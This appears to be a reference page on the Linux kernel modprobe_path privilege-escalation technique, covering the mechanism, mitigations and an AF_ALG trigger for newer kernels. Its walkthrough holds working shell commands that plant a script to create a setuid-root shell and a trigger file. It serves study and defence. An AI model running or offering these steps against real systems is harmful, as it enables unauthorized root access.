# call_usermodehelper privesc

> Abuse a writable kernel global holding a userspace-helper path so the kernel spawns an attacker-controlled binary as root.

## Mechanism

The kernel runs several "usermode helpers" — userspace programs it launches from kernel context to perform tasks such as auto-loading modules or handling core dumps. These run with full root privileges (PID-1's context) via `call_usermodehelper_setup()` → `call_usermodehelper_exec()` → `call_usermodehelper_exec_work()`. The path of the helper is stored in writable kernel globals such as `modprobe_path` (`char modprobe_path[KMOD_PATH_LEN] = CONFIG_MODPROBE_PATH;`, default `/sbin/modprobe`) or `core_pattern`.

!!! note
    This is the canonical *post-exploitation finalizer* once an attacker holds an arbitrary-address-write (AAW) primitive. It requires only one contiguous write to a known global — no leaked heap pointers, no forged `cred`, and it sidesteps `commit_creds`-targeted hardening. The most popular sink is `modprobe_path`: when `execve()` runs a file whose binary format no handler recognizes, `search_binary_handler()` checks the first four bytes; if they are not printable it calls `request_module("binfmt-%04x", ...)` → `__request_module()` → `call_modprobe()`, spawning `modprobe_path` as root.

## Walkthrough

1. Resolve the symbol (KASLR-adjusted) — `kernel_base + offset` from a leak, or on a relaxed box `grep modprobe_path /proc/kallsyms`.
2. Plant the payload and a trigger file with non-printable magic:

```sh
echo -e '#!/bin/sh\nchmod -s /bin/su; cp /bin/sh /tmp/sh; chmod u+s /tmp/sh' > /tmp/x
chmod +x /tmp/x
printf '\xff\xff\xff\xff' > /tmp/dummy   # non-printable magic, no binfmt handler
chmod +x /tmp/dummy
```

3. Use the AAW to overwrite `modprobe_path` with the bytes `"/tmp/x\x00"`.
4. Trigger the format-handler miss by executing `/tmp/dummy` (e.g. `system("/tmp/dummy")`). The kernel fails to find a binfmt handler and runs `/tmp/x` as root.

Expected: `/tmp/sh` appears as a setuid-root shell; `/tmp/sh -p` yields `uid=1000 euid=0`.

??? example "Fileless / post-6.14 trigger via AF_ALG"
    The classic `execve`-with-bad-magic trigger was removed from `search_binary_handler()` in v6.14-rc1 (the legacy block became `return -ENOEXEC;`). A `bind()` on an `AF_ALG` socket with an unknown `salg_type` calls `request_module("algif-%s", sa->salg_type)`, reaching the same usermodehelper path without `execve`. Combined with `memfd_create()`, `modprobe_path` can point at `/proc/<pid>/fd/<fd>` for a fully fileless exploit.

## Mitigation

`CONFIG_STATIC_USERMODEHELPER=y` forces all usermode helpers through a single fixed binary, defeating the overwrite — but it is off in mainstream distros. Restricting unprivileged module autoload and the `AF_ALG` revival path reduces the attack surface.

## References

- [Kernel Exploitation Techniques: modprobe_path (sam4k)](https://sam4k.com/like-techniques-modprobe_path/)
- [Reviving the modprobe_path Technique (Theori)](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
